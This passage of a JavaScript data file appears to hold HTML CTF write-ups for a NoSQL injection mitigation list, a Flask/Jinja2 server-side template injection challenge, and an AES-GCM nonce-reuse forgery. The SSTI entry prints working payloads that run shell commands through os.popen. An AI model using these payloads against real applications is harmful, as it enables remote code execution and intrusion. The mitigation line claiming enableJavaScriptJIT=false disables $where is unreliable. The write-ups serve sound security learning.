            <code>picoCTF{n0sql_1nj3ct10n_byp4ss_...}</code>
          </div>

          <h2>Mitigation</h2>
          <ul>
            <li>Validate and sanitize all user input — reject objects where strings expected</li>
            <li>Use Mongoose/ODM with strict schemas</li>
            <li>Use <code>express-mongo-sanitize</code> or similar middleware</li>
            <li>Use parameterized queries / query builders (e.g., <code>db.users.find({username: user, password: pass})</code>)</li>
            <li>Disable <code>$where</code> if not needed: <code>mongod --setParameter enableJavaScriptJIT=false</code></li>
            <li>Principle of least privilege for DB users</li>
          </ul>
        `
      }
    ],
    solved: 6,
    file: "picoctf-2025"
  },
  "Cryovault Quals 2025": {
    rank: "15th place",
    description: "Cryovault 2025 Qualifiers - heavy crypto and reversing focus.",
    challenges: [
      {
        id: "canonical-sin",
        title: "Canonical Sin",
        category: "Web Exploitation",
        tags: ["flask", "ssti", "jinja2", "rce"],
        content: `
          <h2>Challenge Overview</h2>
          <p>A Flask application with a Server-Side Template Injection (SSTI) vulnerability in Jinja2.</p>

          <h2>Discovery</h2>
          <p>Input field reflects user input in a template:</p>
          <pre><code class="python" data-lang="python">@app.route('/search')
def search():
    q = request.args.get('q', '')
    return render_template_string(f"Results for: {q}")</code></pre>

          <h2>Exploitation</h2>
          <p>Payload to achieve RCE:</p>
          <pre><code class="jinja2" data-lang="jinja2">{{ config.__class__.__init__.__globals__['os'].popen('cat /flag.txt').read() }}</code></pre>
          <p>Or using the <code>request</code> object:</p>
          <pre><code class="jinja2" data-lang="jinja2">{{ request.application.__globals__.__builtins__.__import__('os').popen('id').read() }}</code></pre>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>cryovault{ssti_jinja2_rce_...}</code>
          </div>
        `
      },
      {
        id: "aes-gcm-nonce-reuse",
        title: "AES-GCM Nonce Reuse",
        category: "Cryptography",
        tags: ["aes", "gcm", "nonce-reuse", "forgery"],
        content: `
          <h2>Challenge Overview</h2>
          <p>Two ciphertexts encrypted with the same AES-GCM key and nonce. Recover the authentication key and forge a valid tag for a chosen plaintext.</p>

          <h2>Theory</h2>
          <p>AES-GCM uses CTR mode for encryption and GHASH for authentication. With nonce reuse:</p>
          <ul>
            <li>Keystream is identical → XOR ciphertexts to get plaintext XOR</li>
            <li>GHASH key <code>H</code> can be recovered from known plaintext/ciphertext/tag</li>
          </ul>

          <h2>Attack</h2>
          <p>Given <code>(c1, t1, aad1)</code> and <code>(c2, t2, aad2)</code> with same key/nonce:</p>
          <ol>
            <li>Recover <code>H</code> by solving GHASH equations</li>
            <li>Forge tag for any plaintext using recovered <code>H</code></li>
          </ol>

          <pre><code class="python" data-lang="python">from Crypto.Cipher import AES
from Crypto.Util.strxor import strxor

def ghash(H, A, C):
    # GHASH implementation
    pass

# Recover H from known (A1, C1, T1) and (A2, C2, T2)
# Then forge tag for target (A*, C*)
</code></pre>

          <h2>Flag</h2>
          <div class="writeup-flag">
            <span class="flag-label">Flag</span>
            <code>cryovault{aes_gcm_nonce_reuse_...}</code>
          </div>
        `
      }
    ],
    solved: 2,
    file: "cryovault-quals-2025"
  }
};